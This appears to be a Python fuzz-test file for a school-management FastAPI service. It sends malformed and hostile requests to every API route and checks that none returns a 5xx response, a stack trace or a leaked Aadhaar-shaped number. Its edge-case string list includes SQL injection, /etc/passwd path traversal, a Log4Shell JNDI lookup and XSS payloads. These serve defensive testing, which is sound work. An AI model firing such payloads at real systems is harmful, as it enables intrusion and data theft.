"""API robustness: every route of the live OpenAPI document under hostile input
(NFR-SEC-009..014; replaces the Schemathesis run docs/12 planned, which would have been a new
dependency).

For each operation of ``app.openapi()`` (never the committed file), ``hypothesis`` builds a few
requests from the operation's own parameters and body schema, then breaks them: wrong types,
missing and extra fields, over-long strings, Unicode edge cases (NUL, lone surrogates, bidi
controls, non-Latin digits), invalid UUIDs, huge and negative integers, invalid percent-encoding
in paths and queries, broken or deeply nested JSON and bad ``Idempotency-Key`` / ``If-Match``
headers. Every request is sent as a signed-in member with a broad role:

- tenant routes: a member holding every system role of a fuzz school of its own (every
  module switch on), so the shared synthetic world of the other suites is never changed;
- control-plane routes: an operator with every platform role. Their writes act on shared
  control-plane state (plans, incidents, invoice runs), so every control-plane body is broken in
  its shape (a wrong type, a missing required field or a body that is not JSON) and never reaches
  a handler; GETs get the full treatment;
- public, webhook, fleet-signed and edge-agent routes: unauthenticated (no handle, signature or
  device key), where the answer must be a 4xx.

Every answer must be below 500 (NFR-SEC-009); errors are RFC 9457 problem+json without a stack
trace (NFR-SEC-010); no answer echoes the Aadhaar-shaped number the requests carry, and no error
body holds any Verhoeff-valid 12-digit number (NFR-SEC-011).

Deterministic (``derandomize``) and bounded: ``SOS_FUZZ_EXAMPLES`` examples per operation
(default 6). A deeper run: ``SOS_FUZZ_EXAMPLES=60 pytest apps/api/tests/security/test_api_fuzz.py``.
Synthetic data only.
"""

from __future__ import annotations

import datetime as dt
import importlib.util
import json
import os
import re
import sys
import uuid
from collections.abc import Callable, Iterator
from dataclasses import dataclass
from pathlib import Path
from types import ModuleType
from typing import Any
from urllib.parse import quote

import httpx
import pytest
from fastapi import FastAPI, Request
from fastapi.routing import APIRoute, iter_route_contexts
from fastapi.testclient import TestClient
from hypothesis import HealthCheck, Phase, given, settings
from hypothesis import strategies as st
from sqlalchemy import Engine, text

from app.authz.kv import InMemoryKV, set_kv_store
from app.core.config import get_settings
from app.core.db import auth_session, platform_session
from app.core.errors import PROBLEM_JSON
from app.core.health import PUBLIC_PATHS
from app.core.redaction import contains_full_aadhaar, verhoeff_check_digit
from app.identity import accounts, auth_repository
from app.identity.auth_guards import get_account_principal
from app.identity.hashing import hash_password
from app.identity.principal import Principal, get_operator_principal, get_principal
from app.identity.service_token import SERVICE_TOKEN_HEADER, issue_service_token
from app.main import create_app
from app.platform import api as platform_api
from app.platform import fleet
from app.platform import repository as platform_repo
from app.public import allowlist
from app.tally import agent_auth

pytestmark = [pytest.mark.db, pytest.mark.fuzz]

EXAMPLES = int(os.environ.get("SOS_FUZZ_EXAMPLES", "6"))
# Optional: a file that receives one tab-separated "operation, status" line per request.
STATS = os.environ.get("SOS_FUZZ_STATS", "")
OPERATOR_HEADER = "X-Test-Operator"
PLATFORM_ROLES = (
    "platform_owner",
    "platform_engineer",
    "support_agent",
    "billing_admin",
    "platform_viewer",
)
# A synthetic, Verhoeff-valid 12-digit number: it rides along in strings and must never come
# back in an answer (invariant 4).
AADHAAR = "23456789012" + verhoeff_check_digit("23456789012")
AADHAAR_SPACED = f"{AADHAAR[:4]} {AADHAAR[4:8]} {AADHAAR[8:]}"
# The one designed 503 a hostile body can reach: AI is off in this suite, and a memory the rules
# can't judge alone is never kept unchecked (tests/knowledge/test_memory_api.py).
UNAVAILABLE = {"POST /api/v1/knowledge/memories": "memory_check_unavailable"}
TRACE_MARKERS = ("Traceback (most recent call last)", 'File "', "sqlalchemy.", "psycopg.")


def _load_world() -> ModuleType:
    name = "sos_test_api_world"
    if name not in sys.modules:
        path = Path(__file__).resolve().parents[1] / "api" / "world.py"
        spec = importlib.util.spec_from_file_location(name, path)
        assert spec is not None
        assert spec.loader is not None
        module = importlib.util.module_from_spec(spec)
        sys.modules[name] = module
        spec.loader.exec_module(module)
    return sys.modules[name]


W = _load_world()


# --- the operations ------------------------------------------------------------------------------


@dataclass(frozen=True)
class Operation:
    method: str
    path: str
    kind: str
    # "tenant" | "platform" | "open" (public, webhook, fleet-signed, edge agent) |
    # "sign_in" (the service token of the BFF) | "account" (a person's own account)
    params: tuple[dict[str, Any], ...] = ()
    body: dict[str, Any] | None = None
    body_type: str | None = None  # "json" | "multipart" | "form"
    body_required: bool = False

    @property
    def id(self) -> str:
        return f"{self.method} {self.path}"


def _guard_kind(route: APIRoute) -> str | None:
    for dep in route.dependant.dependencies:
        call = dep.call
        if not hasattr(call, "sos_permission"):
            continue
        if getattr(call, "sos_public_guard", "") == "sign_in_surface":
            return "sign_in"
        if getattr(call, "sos_own_account", False):
            return "account"
        if (
            getattr(call, "sos_fleet_signature", False)
            or hasattr(call, "sos_edge_agent")
            or allowlist.is_public_guard(call)
        ):
            return "open"
        if type(call).__name__ == "RequirePlatform":
            return "platform"
        return "tenant"
    return None


def _operations() -> list[Operation]:
    app = create_app()
    kinds: dict[tuple[str, str], str] = {}
    for rc in iter_route_contexts(app.routes):
        route = rc.original_route
        if isinstance(route, APIRoute):
            kind = _guard_kind(route)
            for method in rc.methods or ():
                if kind is not None:
                    kinds[(method, str(rc.path))] = kind
    spec = app.openapi()
    out: list[Operation] = []
    for path, item in sorted(spec["paths"].items()):
        if path in PUBLIC_PATHS:
            continue
        for lower, op in item.items():
            method = lower.upper()
            if method not in {"GET", "POST", "PUT", "PATCH", "DELETE"}:
                continue
            kind = kinds.get((method, path))
            assert kind is not None, f"{method} {path}: no guard found (route enumeration)"
            body, body_type, required = None, None, False
            request_body = op.get("requestBody")
            if request_body:
                required = bool(request_body.get("required"))
                content = request_body.get("content", {})
                for media, name in (
                    ("application/json", "json"),
                    ("multipart/form-data", "multipart"),
                    ("application/x-www-form-urlencoded", "form"),
                ):
                    if media in content:
                        body, body_type = content[media].get("schema", {}), name
                        break
                else:
                    body, body_type = {}, "json"
            out.append(
                Operation(
                    method,
                    path,
                    kind,
                    tuple(op.get("parameters", [])),
                    body,
                    body_type,
                    required,
                )
            )
    return out


OPERATIONS = _operations()
SPEC_COMPONENTS: dict[str, Any] = create_app().openapi().get("components", {}).get("schemas", {})


def _resolve(schema: dict[str, Any], depth: int = 0) -> dict[str, Any]:
    while "$ref" in schema and depth < 20:
        schema = SPEC_COMPONENTS.get(schema["$ref"].rsplit("/", 1)[-1], {})
        depth += 1
    return schema


# --- strategies -------------------------------------------------------------------------------

EDGE_STRINGS = (
    "",
    " ",
    "\x00",
    "Synthetica\x00Venkata",
    "\ud800",
    "Synthetica \udfff",
    chr(0x202E) + "Synthetica",  # bidi override
    chr(0xFEFF),  # byte order mark
    "".join(map(chr, (0x0C38, 0x0C3F, 0x0C02, 0x0C25, 0x0C1F, 0x0C3F, 0x0C15))),  # Telugu
    "".join(map(chr, (0x0967, 0x0968, 0x0969))),  # Devanagari digits
    "\U0001f600" * 64,
    "x" * 5000,
    "Synthetica " * 400,
    AADHAAR,
    f"Synthetica {AADHAAR_SPACED}",
    "'; DROP TABLE core.tenants; --",
    "../../etc/passwd",
    "%00%2e%2e",
    "${jndi:ldap://synthetic.test/a}",
    "<script>alert(1)</script>",
    "null",
    "9" * 400,
)
HUGE_INTS = (
    -1,
    0,
    2**31,
    2**63,
    -(2**63) - 1,
    10**30,
    -(10**30),
    99999999999,
)
BAD_UUIDS = (
    "not-a-uuid",
    "00000000-0000-0000-0000-00000000000g",
    "00000000000000000000000000000000",
    "0" * 300,
    "{" + str(uuid.UUID(int=1)) + "}",
    str(uuid.UUID(int=0)),
)


def _text() -> st.SearchStrategy[str]:
    return st.one_of(
        st.sampled_from(EDGE_STRINGS),
        st.text(max_size=40),
        st.text(alphabet=st.characters(codec="utf-8"), min_size=200, max_size=600),
    )


def _hostile() -> st.SearchStrategy[Any]:
    """Any JSON value of a type the field probably did not ask for."""
    return st.one_of(
        _text(),
        st.sampled_from(HUGE_INTS),
        st.sampled_from((True, False, None, 1.5e308, -0.0, [], {}, [None], {"": None})),
        st.lists(_text(), max_size=3),
        st.dictionaries(_text(), _text(), max_size=2),
    )


def _plausible(schema: dict[str, Any], depth: int = 0) -> st.SearchStrategy[Any]:  # noqa: PLR0911, PLR0912
    """A value of roughly the right shape whose contents are hostile."""
    schema = _resolve(schema)
    if depth > 3:
        return _hostile()
    for combo in ("anyOf", "oneOf"):
        if combo in schema:
            return st.one_of(*[_plausible(s, depth + 1) for s in schema[combo]])
    if "allOf" in schema:
        return _plausible(schema["allOf"][0], depth + 1)
    if "const" in schema:
        return st.just(schema["const"])
    if "enum" in schema:
        return st.one_of(st.sampled_from(schema["enum"]), _text())
    kind = schema.get("type")
    fmt = schema.get("format")
    if kind == "string":
        if fmt == "uuid":
            return st.one_of(st.sampled_from(BAD_UUIDS), st.uuids().map(str))
        if fmt == "date":
            return st.one_of(
                st.dates().map(dt.date.isoformat),
                st.sampled_from(("0000-00-00", "9999-12-31", "2026-02-30", "-1-01-01")),
            )
        if fmt == "date-time":
            return st.one_of(
                st.datetimes(timezones=st.just(dt.UTC)).map(dt.datetime.isoformat),
                st.sampled_from(("9999-12-31T23:59:59Z", "2026-11-16T25:00:00", "now")),
            )
        return _text()
    if kind in {"integer", "number"}:
        return st.one_of(st.sampled_from(HUGE_INTS), st.integers(-5, 5))
    if kind == "boolean":
        return st.one_of(st.booleans(), _hostile())
    if kind == "array":
        items = schema.get("items", {})
        return st.lists(_plausible(items, depth + 1), max_size=3)
    if kind == "object" or "properties" in schema:
        return _object(schema, depth + 1, broken=False)
    return _hostile()


def _object(schema: dict[str, Any], depth: int, *, broken: bool) -> st.SearchStrategy[Any]:
    schema = _resolve(schema)
    props: dict[str, Any] = schema.get("properties", {})
    required = set(schema.get("required", []))

    @st.composite
    def build(draw: st.DrawFn) -> Any:
        value: dict[str, Any] = {}
        for name, sub in props.items():
            choice = draw(st.sampled_from(("plausible", "plausible", "hostile", "omit")))
            if choice == "omit":
                continue
            value[name] = draw(_hostile() if choice == "hostile" else _plausible(sub, depth))
        if draw(st.booleans()):
            value[draw(st.sampled_from(("extra", "__proto__", "tenant_id", "\x00")))] = draw(
                _hostile()
            )
        if broken:
            # Control plane: always break the shape, so no handler runs on shared state.
            if bool(required) and draw(st.booleans()):
                value.pop(draw(st.sampled_from(sorted(required))), None)
            elif props:
                name = draw(st.sampled_from(sorted(props)))
                value[name] = draw(st.sampled_from(({"$": [None]}, [[[]]], {"nested": {}})))
            else:
                return draw(st.sampled_from(([], "x", 1, None)))
        return value

    return build()


RAW_BODIES = (
    b"{",
    b"\xff\xfe\x00",
    b"null",
    b"[]",
    b'"\\ud800"',
    b'{"a": 1e999999}',
    b"[" * 5000 + b"]" * 5000,
    b'{"a":' * 3000 + b"1" + b"}" * 3000,
    b'{"a": "\\u0000"}',
    b"1" * 5000,
)
BAD_IDEMPOTENCY_KEYS = (b"", b" ", b"short", b"x" * 300, b"key with spaces!", b"\xff\xfe", b"../")
BAD_IF_MATCH = (b'"abc"', b'W/"x"', b"*", b"99999999999999999999999", b'"-1"', b"\xff")


def _path_value() -> st.SearchStrategy[str]:
    raw = st.one_of(
        st.sampled_from(BAD_UUIDS).map(str.encode),
        st.sampled_from(EDGE_STRINGS).map(lambda s: s.encode("utf-8", "surrogatepass")),
        st.sampled_from(HUGE_INTS).map(lambda n: str(n).encode()),
        st.sampled_from((b"\xff", b"\xed\xa0\x80", b"%", b"a/b", b"..", b".")),
        st.uuids().map(lambda u: str(u).encode()),
    )
    return raw.map(lambda b: quote(b, safe="")).filter(lambda s: s not in {"", ".", ".."})


def _query_value(schema: dict[str, Any]) -> st.SearchStrategy[str]:
    def encoded(value: Any) -> str:
        raw = value if isinstance(value, str) else json.dumps(value)
        return quote(raw.encode("utf-8", "surrogatepass"), safe="")

    return st.one_of(
        _plausible(schema).map(encoded),
        st.sampled_from(("%ff", "%ED%A0%80", "%00", "%", "%zz", "a" * 3000)),
    )


@dataclass
class Fuzz:
    client: TestClient
    tenant_headers: dict[str, str]
    operator_headers: dict[str, str]
    real_ids: tuple[str, ...]


# --- fixtures ---------------------------------------------------------------------------------


def _operator_principal(request: Request) -> Principal:
    from app.core.errors import Unauthenticated

    subject = request.headers.get(OPERATOR_HEADER)
    if not subject:
        raise Unauthenticated()
    now = dt.datetime.now(dt.UTC)
    return Principal(
        subject=subject,
        issuer=W.SUPPORT_ISSUER,
        kind="operator",
        auth_time=now - dt.timedelta(seconds=30),
        mfa=True,
        session_id="synthetic-fuzz-session",
        expires_at=now + dt.timedelta(minutes=5),
    )


def _switch_everything_on(admin: Engine, tenant_id: uuid.UUID) -> None:
    """Every per-school module on, so requests reach the handlers behind the switches."""
    with admin.begin() as c:
        c.execute(
            text(
                "UPDATE core.tenants SET boards = ARRAY['CBSE','BSEAP'], settings = "
                "coalesce(settings, '{}'::jsonb) || jsonb_build_object('fees_enabled', true, "
                "'admissions_enabled', true, 'hpc_enabled', true, "
                "'staff_register_enabled', true) WHERE id = :t"
            ),
            {"t": tenant_id},
        )
        for flag in ("fees.enabled", "tally.connector.enabled"):
            c.execute(
                text(
                    "INSERT INTO platform.feature_flags (id, key, tenant_id, enabled) "
                    "VALUES (:i, :k, :t, true) ON CONFLICT (key, tenant_id) "
                    "DO UPDATE SET enabled = true"
                ),
                {"i": uuid.uuid4(), "k": flag, "t": tenant_id},
            )


def _operator() -> str:
    oid = uuid.uuid4()
    subject = f"op-fuzz-{oid.hex}"
    with platform_session() as s:
        s.execute(
            text(
                "INSERT INTO platform.operators (id, idp_subject, email, display_name, status, "
                "mfa_enrolled) VALUES (:i, :s, :e, 'Synthetic Fuzz Operator', 'active', true)"
            ),
            {"i": oid, "s": subject, "e": f"fuzz-{oid.hex[:10]}@example.test"},
        )
        platform_repo.set_operator_roles(s, oid, list(PLATFORM_ROLES), None)
    return subject


def _account_principal() -> Principal:
    """A staff person with a real account, a password and an open, just confirmed session (made
    again whenever a request ended it), so ``/me/*`` requests reach the service."""
    if not _ACCOUNT:
        created = accounts.create_account(
            realm="staff",
            display_name="Synthetic Fuzz",
            sign_in_name=f"fuzz.{uuid.uuid4().hex[:10]}",
            actor=accounts.SYSTEM,
        )
        _ACCOUNT.append(created.id)
    moment = auth_repository.now()
    with auth_session() as session:
        if auth_repository.get_credential(session, _ACCOUNT[0]) is None:
            auth_repository.set_credential(
                session, _ACCOUNT[0], hash_password("fuzz person here 9")
            )
        row = auth_repository.add_session(session, _ACCOUNT[0], mfa=True, hours=1, moment=moment)
    return Principal(
        subject=str(_ACCOUNT[0]),
        issuer=get_settings().staff_issuer,
        kind="user",
        auth_time=moment,
        mfa=True,
        session_id=str(row.id),
        expires_at=moment + dt.timedelta(minutes=5),
    )


_ACCOUNT: list[uuid.UUID] = []


@pytest.fixture(scope="module")
def fuzz(admin_engine: Engine, app_engine: Engine, platform_engine: Engine) -> Iterator[Fuzz]:
    world = W.build_world(admin_engine)
    school = world.a
    _switch_everything_on(admin_engine, school.tenant_id)
    # The caller holds every system role of the school (school-wide), so requests pass the
    # permission check and reach validation and the handlers.
    caller = W.add_member(admin_engine, school.tenant_id, list(W.ROLES))
    # Ids a request may name in its path: the school's own structure and a member that is not
    # the caller (never the caller's own membership, so the run keeps its permissions).
    target = school.people["target"]
    real = [*map(str, school.ids.values()), str(target.user_id), str(target.membership_id)]
    real += [str(world.b.ids["year"]), str(world.b.people["target"].user_id)]
    set_kv_store(InMemoryKV())
    app: FastAPI = create_app()
    app.dependency_overrides[get_principal] = W.fake_principal
    app.dependency_overrides[get_operator_principal] = _operator_principal
    app.dependency_overrides[get_account_principal] = _account_principal
    # The CI key wrapper of the other suites (no SOS_LOCAL_DEV_MASTER_KEY in the test process).
    for wrapper_dependency in (
        platform_api.get_key_wrapper,
        fleet.get_fleet_key_wrapper,
        agent_auth.get_agent_key_wrapper,
    ):
        app.dependency_overrides[wrapper_dependency] = W.wrapper
    with TestClient(app, raise_server_exceptions=False) as client:
        yield Fuzz(
            client=client,
            tenant_headers={
                W.SUBJECT_HEADER: caller.subject,
                W.MFA_HEADER: "true",
                W.AUTH_AGE_HEADER: "30",
            },
            operator_headers={OPERATOR_HEADER: _operator()},
            real_ids=tuple(real),
        )
    set_kv_store(None)


# --- requests ---------------------------------------------------------------------------------


@dataclass
class Built:
    method: str
    url: str
    headers: dict[str, Any]
    content: bytes | None = None
    files: dict[str, Any] | None = None
    data: dict[str, Any] | None = None


def _build(draw: Callable[..., Any], op: Operation, fuzz: Fuzz, *, signed_in: bool) -> Built:  # noqa: PLR0912, PLR0915
    url = op.path
    query: list[str] = []
    headers: dict[str, Any] = {}
    if signed_in and op.kind == "sign_in":
        headers[SERVICE_TOKEN_HEADER] = issue_service_token()
    elif signed_in and op.kind == "tenant":
        headers.update(fuzz.tenant_headers)
    elif signed_in and op.kind == "platform":
        headers.update(fuzz.operator_headers)
    for declared in op.params:
        param = _resolve(declared)
        where, name = param.get("in"), str(param.get("name"))
        schema = param.get("schema", {})
        if where == "path":
            value = draw(
                st.one_of(_path_value(), st.sampled_from(fuzz.real_ids))
                if fuzz.real_ids
                else _path_value()
            )
            url = url.replace("{" + name + "}", value)
        elif where == "query":
            choice = draw(st.sampled_from(("omit", "value", "value", "repeat")))
            if choice == "omit":
                continue
            value = draw(_query_value(schema))
            query.append(f"{quote(name)}={value}")
            if choice == "repeat":
                query.append(f"{quote(name)}={draw(_query_value(schema))}")
        elif where == "header" and name.lower() not in {"authorization", "cookie"}:
            if draw(st.booleans()):
                headers[name] = draw(st.sampled_from(BAD_IF_MATCH + BAD_IDEMPOTENCY_KEYS))
    if draw(st.booleans()):
        query.append(f"{quote(draw(st.sampled_from(('unknown', 'limit', 'cursor', '%00'))))}=%ff")
    if op.method != "GET":
        choice = draw(st.sampled_from(("bad", "bad", "valid", "omit")))
        if choice == "bad":
            headers["Idempotency-Key"] = draw(st.sampled_from(BAD_IDEMPOTENCY_KEYS))
        elif choice == "valid":
            headers["Idempotency-Key"] = str(uuid.uuid4())
        if draw(st.booleans()):
            headers["If-Match"] = draw(st.sampled_from(BAD_IF_MATCH))
    if query:
        url += "?" + "&".join(query)
    built = Built(op.method, url, headers)
    if op.body is None and op.method == "GET":
        return built
    broken = signed_in and op.kind == "platform"
    mode = draw(st.sampled_from(("schema", "schema", "schema", "raw", "none")))
    if op.body_type in {"multipart", "form"} and mode == "schema":
        name = draw(st.sampled_from(("file", "upload", "data", "\x00")))
        file_bytes = draw(st.binary(max_size=64))
        built.files = {name: (draw(st.sampled_from(("x.pdf", "a" * 300, "..\\..\\x"))), file_bytes)}
        built.data = {"title": draw(st.sampled_from(EDGE_STRINGS)).encode("utf-8", "surrogatepass")}
        return built
    if mode == "none" and not broken:
        return built
    if mode == "raw" or (mode == "none" and broken):
        built.content = draw(st.sampled_from(RAW_BODIES))
        built.headers["Content-Type"] = draw(
            st.sampled_from(("application/json", "text/plain", "application/json; charset=latin-1"))
        )
        return built
    schema = _resolve(op.body or {})
    payload: Any
    if schema.get("type") == "object" or "properties" in schema:
        payload = draw(_object(schema, 0, broken=broken))
    elif broken:
        payload = draw(st.sampled_from(({"$": [None]}, [[[]]], "x")))
    else:
        payload = draw(st.one_of(_plausible(schema), _hostile()))
    built.content = json.dumps(payload).encode()  # ensure_ascii: lone surrogates as \ud800 escapes
    built.headers["Content-Type"] = "application/json"
    return built


def _check(op: Operation, built: Built, res: httpx.Response, *, signed_in: bool) -> None:
    where = f"{op.id} -> {built.method} {built.url[:200]}"
    if not (res.status_code == 503 and res.json().get("code") == UNAVAILABLE.get(op.id)):
        assert res.status_code < 500, f"{where}: {res.status_code} {res.text[:300]}"
    body = res.text
    assert AADHAAR not in body, f"{where}: the Aadhaar-shaped input came back"
    assert AADHAAR_SPACED not in body, f"{where}: the Aadhaar-shaped input came back"
    if not signed_in:
        assert 400 <= res.status_code < 500, f"{where}: {res.status_code} without credentials"
    if res.status_code >= 400:
        media = res.headers.get("content-type", "")
        assert media.startswith(PROBLEM_JSON), f"{where}: {res.status_code} {media}"
        problem = res.json()
        assert problem["status"] == res.status_code, where
        assert {"type", "title", "status"} <= set(problem), where
        for marker in TRACE_MARKERS:
            assert marker not in body, f"{where}: stack trace or driver text in the answer"
        assert not contains_full_aadhaar(re.sub(r"[0-9a-fA-F-]{36}", "", body)), where


def _send(fuzz: Fuzz, built: Built) -> httpx.Response:
    res: httpx.Response = fuzz.client.request(
        built.method,
        built.url,
        headers=built.headers,
        content=built.content,
        files=built.files,
        data=built.data,
    )
    return res


FUZZ_SETTINGS = settings(
    max_examples=EXAMPLES,
    derandomize=True,
    deadline=None,
    database=None,
    phases=(Phase.explicit, Phase.generate),
    suppress_health_check=list(HealthCheck),
)


def _run(op: Operation, fuzz: Fuzz, *, signed_in: bool) -> None:
    @FUZZ_SETTINGS
    @given(data=st.data())
    def case(data: st.DataObject) -> None:
        built = _build(data.draw, op, fuzz, signed_in=signed_in)
        res = _send(fuzz, built)
        if STATS:
            # How deep the run reached: one "operation status" line per request (no bodies).
            with Path(STATS).open("a", encoding="utf-8") as out:
                print(op.id, res.status_code, sep=chr(9), file=out)
        _check(op, built, res, signed_in=signed_in)

    case()


SIGNED = [op for op in OPERATIONS if op.kind != "open"]
OPEN = [op for op in OPERATIONS if op.kind in ("open", "sign_in")]


@pytest.mark.parametrize("op", SIGNED, ids=lambda op: op.id)
def test_NFR_SEC_009_no_route_answers_5xx_to_hostile_input(op: Operation, fuzz: Fuzz) -> None:
    """Signed in with a broad role: the fuzz school's owner, or an operator with every role."""
    _run(op, fuzz, signed_in=True)


@pytest.mark.parametrize("op", OPEN, ids=lambda op: op.id)
def test_NFR_SEC_012_machine_and_public_routes_answer_4xx_without_credentials(
    op: Operation, fuzz: Fuzz
) -> None:
    """Public, webhook, fleet-signed and edge-agent routes, without a handle, signature or key."""
    _run(op, fuzz, signed_in=False)


def test_NFR_SEC_009_the_suite_covers_every_operation() -> None:
    """The walk is over the live document: every guarded operation is here, by kind."""
    kinds = {op.kind for op in OPERATIONS}
    assert kinds == {"tenant", "platform", "open", "sign_in", "account"}
    assert len(OPERATIONS) > 500
    assert len({op.id for op in OPERATIONS}) == len(OPERATIONS)
